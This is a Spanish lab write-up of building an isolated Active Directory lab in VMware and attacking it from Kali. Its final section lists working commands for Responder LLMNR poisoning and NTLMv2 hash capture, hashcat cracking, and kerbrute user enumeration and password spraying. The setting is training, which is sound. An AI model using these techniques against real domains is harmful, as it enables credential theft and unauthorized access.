## 1. 🏗️ Parte 1: Creación del Laboratorio (VMware y Active Directory)

Construimos la infraestructura base para nuestro ataque.

* **Acción:** Creamos 3 VMs de Windows (Server 2019, Win10, Win11) y 1 VM de Kali Linux.
* **Red (VMware):** Configuramos todas las VMs para usar una red aislada (Host-Only o Red Interna) en el rango `192.168.100.0/24`.
* **Servidor (DC01):**
    * Asignamos la IP estática `192.168.100.10` y DNS `127.0.0.1`.
    * Instalamos los roles `"Servicios de dominio de Active Directory"` y `"Servidor DNS"`.
    * Promovimos el servidor a un Controlador de Dominio para un nuevo bosque: `grupomutual.local`.
* **Clientes (Win10/Win11):**
    * Asignamos IPs estáticas (ej. `...20`, `...30`) y apuntamos su DNS a `192.168.100.10`.
    * Unimos las máquinas al dominio `grupomutual.local`.
* **Poblar el Dominio:** Usamos herramientas administrativas en el DC01.
    * `dsa.msc`: (Usuarios y equipos de Active Directory) Para crear OUs (Ventas, Empleados), usuarios (`j.perez`, `a.sistemas`) y grupos (G_Ventas, G_TI).
    * `gpmc.msc`: (Administración de directivas de grupo) Para crear y vincular una GPO (GPO_Fondo_Ventas) y forzar un fondo de pantalla.
    * `gpupdate /force`: (Ejecutado en el cliente) Para forzar la aplicación de la nueva GPO.

---

## 2. ⚔️ Parte 2: Configuración de la Máquina Atacante (Kali)

Preparamos nuestra VM de Kali para tener acceso tanto al laboratorio como a Internet.

* **Doble Red (VMware):**
    * Adaptador 1 (`eth0`): Conectado a la Red del Laboratorio (Host-Only).
    * Adaptador 2 (`eth1`): Conectado a `Bridged` (Puente) para acceso a Internet.
* **El Problema:** Tuvimos un conflicto de red. `eth0` tenía un "gateway" fantasma (`192.168.100.1`) que bloqueaba el gateway real de `eth1`.

---

## 3. 🌐 Parte 3: Comandos de Solución de Red (Kali)

Estos son los comandos que usamos para diagnosticar y arreglar la conexión a Internet en Kali.

* **Diagnóstico:**
    * `ip a`: Para ver nuestras interfaces e IPs.
    * `ip route`: Comando clave que nos mostró las dos rutas `default` (dos gateways) en conflicto.
    * `ping -c 3 8.8.8.8`: Para probar la conexión a Internet (fallaba).
* **Solución (Arreglos):**
    * `sudo ip route del default via 192.168.100.1 dev eth0`: El arreglo temporal para eliminar manualmente la ruta incorrecta.
    * `sudo nmtui`: El arreglo permanente. Usamos esta interfaz para `Editar una conexión` -> seleccionar `eth0` -> y borrar la IP del campo `Gateway`.
    * `sudo systemctl restart NetworkManager`: Para aplicar los cambios de `nmtui` sin reiniciar.

---

## 4. 🕵️ Parte 4: Fase de Pentesting (Enumeración y Ataque)

Una vez con la red funcional, comenzamos los ataques.

* **Instalación de Herramientas:**
    * `sudo apt update`: Para actualizar la lista de paquetes.
    * `sudo apt install enum4linux-ng`: Para instalar el enumerador de AD.
    * `sudo apt install responder`: Para el ataque LLMNR.
    * `sudo apt install kerbrute`: Para la enumeración y pulverización de Kerberos.
* **Fase 1: Reconocimiento (Nmap y Enum4linux)**
    * `sudo nmap -sV -sC 192.168.100.0/24 -oN nmap_scan.txt`: Escaneó la red, encontrando hosts y servicios.
    * `enum4linux-ng -A 192.168.100.10`: Enumeró el AD. Resultado clave: `STATUS_ACCESS_DENIED` (no pudimos listar usuarios anónimamente) y `SMB signing required: true` (el DC está protegido contra ataques de relay).
* **Fase 2: Ataque 1 - Envenenamiento LLMNR (Responder)**
    * `sudo responder -I eth0 -v`: Inició el atacante `Responder` en la red del laboratorio.
    * **(Acción en Windows 10):** Escribimos `\\servidor-falso` en el explorador para forzar un error de red.
    * **(Resultado en Kali):** `Responder` capturó el hash NTLMv2 del usuario `j.perez`.
    * `echo "[HASH...]" > hash_capturado.txt`: Guardamos el hash en un archivo.
    * `hashcat -m 5600 hash_capturado.txt mi_lista.txt`: El comando para crackear el hash (`-m 5600` es para NTLMv2) contra una lista de contraseñas.
* **Fase 3: Ataque 2 - Adivinación y Pulverización (Kerbrute)**
    * `nano usuarios_potenciales.txt`: Creamos un diccionario de posibles nombres de usuario (ej. `admin`, `j.perez`, `soporte`).
    * `kerbrute userenum -d grupomutual.local --dc 192.168.100.10 usuarios_potenciales.txt`: Enumeración de usuarios. `Kerbrute` usó nuestra lista y confirmó cuáles usuarios sí existían en el dominio (`administrator`, `j.perez`, `a.sistemas`).
    * `kerbrute passwordspray -d grupomutual.local --dc 192.168.100.10 usuarios_validos.txt 'P@ssw0rd123!'`: Ataque de Pulverización. Probamos una sola contraseña (`'P@ssw0rd123!'`) contra la lista de usuarios válidos, encontrando con éxito las credenciales de `j.perez` y `a.sistemas`.